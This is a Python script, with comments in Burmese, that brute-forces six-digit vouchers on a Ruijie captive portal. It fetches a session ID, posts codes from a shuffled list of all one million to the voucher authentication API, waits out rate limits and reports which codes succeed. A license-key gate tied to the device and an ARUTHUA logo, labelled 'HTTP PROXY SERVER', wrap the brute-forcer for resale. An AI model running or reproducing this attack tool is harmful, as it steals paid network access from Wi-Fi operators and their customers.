import re
import sys
import time
import math
import random
import aiohttp
import asyncio
import base64
import hashlib
import hmac
import json
import os
import shutil
import subprocess
from datetime import date, datetime

# ==================================================================
#  ORIGINAL RUIJIE CODE (UNCHANGED - မူရင်းအတိုင်း လုံးဝမပြောင်း)
# ==================================================================
F = 0
S = 0
R = 0
start = None
N = 1_000_000
a = random.choice([x for x in range(1, N) if math.gcd(x,N) == 1])
b = random.randrange(N)
i = 0

async def six():
    global i
    if i >= N:
        return []
    result = [f"{(a*j+b)%N:06d}" for j in range(i, min(i+7, N))]
    i += len(result)
    return result

headers = {
    'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'accept-language': 'en-US,en;q=0.9',
    'priority': 'u=0, i',
    'referer': "http://192.168.0.1",
    'sec-ch-ua': '"Chromium";v="148", "Microsoft Edge";v="148", "Not/A)Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Android"',
    'sec-fetch-dest': 'document',
    'sec-fetch-mode': 'navigate',
    'sec-fetch-site': 'same-origin',
    'upgrade-insecure-requests': '1',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36 Edg/148.0.0.0',
    'cookie': 'sensorsdata2015jssdkcross=%7B%22distinct_id%22%3A%2219e0ddbd9f2152-0df941f2efc6b08-4c657b58-1327104-19e0ddbd9f3a60%22%2C%22first_id%22%3A%22%22%2C%22props%22%3A%7B%22%24latest_traffic_source_type%22%3A%22%E8%87%AA%E7%84%B6%E6%90%9C%E7%B4%A2%E6%B5%81%E9%87%8F%22%2C%22%24latest_search_keyword%22%3A%22%E6%9C%AA%E5%8F%96%E5%88%B0%E5%80%BC%22%2C%22%24latest_referrer%22%3A%22https%3A%2F%2Fgemini.google.com%2F%22%7D%2C%22identities%22%3A%22eyIkaWRlbnRpdHlfY29va2llX2lkIjoiMTllMGRkYmQ5ZjIxNTItMGRmOTQxZjJlZmM2YjA4LTRjNjU3YjU4LTEzMjcxMDQtMTllMGRkYmQ5ZjNhNjAifQ%3D%3D%22%2C%22history_login_id%22%3A%7B%22name%22%3A%22%22%2C%22value%22%3A%22%22%7D%2C%22%24device_id%22%3A%2219e0ddbd9f2152-0df941f2efc6b08-4c657b58-1327104-19e0ddbd9f3a60%22%7D'
}

async def get_session_id(session):
    try:
        async with session.get("http://192.168.0.1", headers=headers, allow_redirects=True) as request:
            href = await request.text()
            url = "https://portal-as.ruijienetworks.com" + re.search("href='(.*?)'</script>", str(href)).group(1)
            async with session.get(url, headers=headers) as req:
                response = str(req.url)
                session_id = re.search(r"[?&]sessionId=([a-zA-Z0-9]+)", response)
                if not session_id:
                    return None
                return session_id.group(1)
    except:
        return False
        
async def auth(session, session_id, auth_code):
    global S, F, R
    data = {
        "accessCode": auth_code,
        "sessionId": session_id,
        "apiVersion": 1,
    }
    headers = {
        "authority": "portal-as.ruijienetworks.com",
        "accept": "*/*",
        "accept-language": "en-US,en;q=0.9",
        "content-type": "application/json",
        "origin": "https://portal-as.ruijienetworks.com",
        "referer": (
            f"https://portal-as.ruijienetworks.com/download/static/maccauth/src/index.html"
            f"?RES=./../expand/res/mrlev58jlgslg49ervu&IS_EG=0&sessionId={session_id}"
        ),
        "sec-ch-ua": '"Chromium";v="139", "Not;A=Brand";v="99"',
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    }
    for _ in range(3):
        try:
            async with session.post("https://portal-as.ruijienetworks.com/api/auth/voucher/?lang=en_US", json=data, headers=headers) as response:
                body = await response.text()
                if "logonUrl" in body:
                    print(f"\r\033[1;32mSuccess: {auth_code}  ")
                    S +=1
                elif "expired" in body:
                    print(f"\r\033[1;33mExpired: {auth_code}  ")
                    F += 1
                elif "Authentication failed" in body:
                    F +=1
                elif "STA" in body:
                    print(f"\r\033[1;35mSTA: {auth_code}  ")
                    F +=1
                else:
                    print(f"\r\033[1;31mUnknown: {auth_code}|{body}  ")
                elapsed = int(time.time() - start)
                h, r = divmod(elapsed, 3600)
                m, s = divmod(r, 60)
                sys.stdout.write(f"\r\033[2K\033[1;00m[\033[1;32m{str(F+S)}\033[1;00m|\033[1;33m{N}\033[1;00m] \033[1;00mSuccess: \033[1;32m{str(S)} \033[1;00mRetry: \033[1;31m{str(R)} \033[1;00mRunning: \033[1;32m{h:02}h:{m:02}m:{s:02}s")
                sys.stdout.flush()
                return
        except Exception as err:
            R +=1

async def main():
    timeout = aiohttp.ClientTimeout(total=30)
    connector = aiohttp.TCPConnector(limit=10)
    session = aiohttp.ClientSession(
        timeout=timeout,
        connector=connector,
    )
    condition = True
    global start
    start = time.time()
    while condition:
        tasks = []
        auth_code_list = await six()
        while True:
            session_id = await get_session_id(session=session)
            if session_id is None:
                print("\r[!] Session Rate Limit Captured. Waiting 2 minutes.")
                await asyncio.sleep(120)
                continue
            if not session_id:
                continue
            if session_id:
                break
        for auth_code in auth_code_list:
            tasks.append(asyncio.create_task(auth(session=session, session_id=session_id, auth_code=auth_code)))
        await asyncio.gather(*tasks)
        await asyncio.sleep(12)


# ==================================================================
#  ARUTHUA LICENSE, ID & LOGO SYSTEM (မူရင်း aruthua.py အတိုင်း)
# ==================================================================
_SECRET = b"666d13e70e703b449557daa5813f5e3f"
EPOCH = date(2020, 1, 1)
ACTIVATE_WINDOW = 3
LIC_FILE = os.path.expanduser("~/.aruthua_license")
ID_FILE = os.path.expanduser("~/.aruthua_id")

RST = "\033[0m"
ANSI_RE = re.compile(r"\033\[[0-9;?]*[A-Za-z]")

def c(code, text, bold=False):
    return f"\033[{'1;' if bold else ''}38;5;{code}m{text}{RST}"

def dim(text):
    return c(244, text)

def vlen(s):
    return len(ANSI_RE.sub("", s))

def pad(s, n):
    return s + " " * max(0, n - vlen(s))

def center(s, w):
    return " " * max(0, (w - vlen(s)) // 2) + s

def box(title, rows, w, color=39):
    inner = w - 4
    top = c(color, "┌─ ") + c(color, title, True) + c(color, " " + "─" * (w - 5 - len(title)) + "┐")
    bot = c(color, "└" + "─" * (w - 2) + "┘")
    body = [c(color, "│") + " " + pad(r, inner) + " " + c(color, "│") for r in rows]
    return [top] + body + [bot]

LOGO = [
    ("▄▀█", "█▀█"),  # A
    ("█▀█", "█▀▄"),  # R
    ("█ █", "█▄█"),  # U
    ("▀█▀", " █ "),  # T
    ("█ █", "█▀█"),  # H
    ("█ █", "█▄█"),  # U
    ("▄▀█", "█▀█"),  # A
]
LOGO_BIG = {
    "A": [" ███ ", "█   █", "█████", "█   █", "█   █"],
    "R": ["████ ", "█   █", "████ ", "█  █ ", "█   █"],
    "U": ["█   █", "█   █", "█   █", "█   █", " ███ "],
    "T": ["█████", "  █  ", "  █  ", "  █  ", "  █  "],
    "H": ["█   █", "█   █", "█████", "█   █", "█   █"],
}
WORD = "ARUTHUA"
GRAD = [51, 45, 39, 33, 99, 135, 171]

def logo_lines(w):
    L = []
    if w >= 42:
        for row in range(5):
            line = " ".join(c(GRAD[i], LOGO_BIG[ch][row], True) for i, ch in enumerate(WORD))
            L.append(center(line, w))
    else:
        for row in (0, 1):
            line = " ".join(c(GRAD[i], LOGO[i][row], True) for i in range(len(LOGO)))
            L.append(center(line, w))
    L.append("")
    L.append(center(dim("─── ") + c(250, "HTTP PROXY SERVER", True) + dim(" ───"), w))
    L.append(center(c(213, "Owens ", True) + c(51, "@aruthua", True), w))
    L.append("")
    return L

def _sign(dev, payload):
    msg = dev + "|" + json.dumps(payload, sort_keys=True)
    return hmac.new(_SECRET, msg.encode(), hashlib.sha256).hexdigest()

def fmt_dt(ts):
    return datetime.fromtimestamp(ts).strftime("%Y-%m-%d %H:%M")

def device_id():
    try:
        with open(ID_FILE) as f:
            v = f.read().strip()
        if re.fullmatch(r"\d{8,10}", v):
            return v
    except Exception:
        pass
    raw = ""
    try:
        raw = subprocess.run(["settings", "get", "secure", "android_id"],
                             capture_output=True, text=True, timeout=5).stdout.strip()
    except Exception:
        pass
    if re.fullmatch(r"[0-9a-f]{16}", raw):
        n = int(hashlib.sha256(("aruthua:" + raw).encode()).hexdigest(), 16)
    else:
        n = int.from_bytes(os.urandom(8), "big")
    v = str(n % 9000000000 + 1000000000)
    try:
        with open(ID_FILE, "w") as f:
            f.write(v)
    except Exception:
        pass
    return v

def load_license(dev):
    try:
        with open(LIC_FILE) as f:
            d = json.load(f)
        sig = d.pop("sig", "")
        if hmac.compare_digest(sig, _sign(dev, d)):
            return d
    except Exception:
        pass
    return {}

def save_license(dev, d):
    body = {k: v for k, v in d.items() if k != "sig"}
    out = dict(body)
    out["sig"] = _sign(dev, body)
    try:
        with open(LIC_FILE, "w") as f:
            json.dump(out, f)
    except Exception:
        pass

def touch_license(lic, now):
    lic["st"]["last"] = now
    save_license(lic["dev"], lic["st"])

def parse_key(key, dev):
    k = re.sub(r"[^A-Z2-7]", "", key.upper())
    if len(k) != 24:
        return None, "Invalid key format"
    try:
        raw = base64.b32decode(k)
    except Exception:
        return None, "Invalid key format"
    issue = int.from_bytes(raw[:2], "big")
    days = int.from_bytes(raw[2:4], "big")
    tag = hmac.new(_SECRET, f"{dev}:{issue}:{days}".encode(), hashlib.sha256).digest()[:11]
    if days < 1 or not hmac.compare_digest(raw[4:], tag):
        return None, "Key is not valid for this device"
    return (issue, days, hashlib.sha256(k.encode()).hexdigest()[:16]), None

def activate(key, dev, st):
    parsed, err = parse_key(key, dev)
    if err:
        return None, err
    issue, days, kid = parsed
    if kid in st.get("used", []):
        return None, "This key was already used"
    today = (date.today() - EPOCH).days
    if today < issue - 1:
        return None, "Phone date is wrong. Set the correct date."
    if today > issue + ACTIVATE_WINDOW:
        return None, "This key is too old. Ask the owner for a new key."
    now = time.time()
    if now < st.get("last", 0) - 600:
        return None, "Phone date/time was changed. Set the correct time."
    return {
        "start": now,
        "end": now + days * 86400,
        "days": days,
        "last": now,
        "used": st.get("used", []) + [kid],
    }, None

def license_screen(dev, err=None):
    w = max(36, min(shutil.get_terminal_size((44, 24)).columns, 50))
    out = sys.stdout
    out.write("\033[2J\033[H")
    for line in logo_lines(w):
        out.write(line + "\n")
    for line in box("ACTIVATION", [
        dim("Device ID  ") + c(226, dev, True),
        "",
        dim("Send this Device ID to the owner"),
        dim("to get your license key."),
    ], w, 213):
        out.write(line + "\n")
    if err:
        out.write("\n" + c(196, "x " + err, True) + "\n")
    out.write("\n")
    out.flush()

def license_gate():
    dev = device_id()
    st = load_license(dev)
    err = None
    now = time.time()
    if st.get("end"):
        if now < st.get("last", 0) - 600:
            err = "Phone date/time was changed. Set the correct time."
        elif now > st["end"]:
            err = "License expired on " + fmt_dt(st["end"])
        else:
            lic = {"dev": dev, "end": st["end"], "st": st}
            touch_license(lic, now)
            return lic
    while True:
        license_screen(dev, err)
        try:
            key = input(c(51, "Enter key ", True) + dim("(blank = exit)") + c(51, " > ", True)).strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return None
        if not key:
            return None
        new, err = activate(key, dev, st)
        if not err:
            save_license(dev, new)
            print(c(82, f"\nActivated! {new['days']} day(s), until {fmt_dt(new['end'])}", True))
            time.sleep(1.5)
            return {"dev": dev, "end": new["end"], "st": new}

# ==================================================================
#  STARTUP
# ==================================================================
if __name__ == "__main__":
    # License စစ်ဆေးခြင်း (Logo နဲ့ Device ID ပါဝင်မယ်)
    lic = license_gate()
    if not lic:
        print("Exiting...")
        sys.exit(1)
        
    try:
        # မူရင်း Code ကို စတင်ခြင်း
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n\033[1;31m[!] ရပ်ဆိုင်းလိုက်ပါပြီ။\033[0m")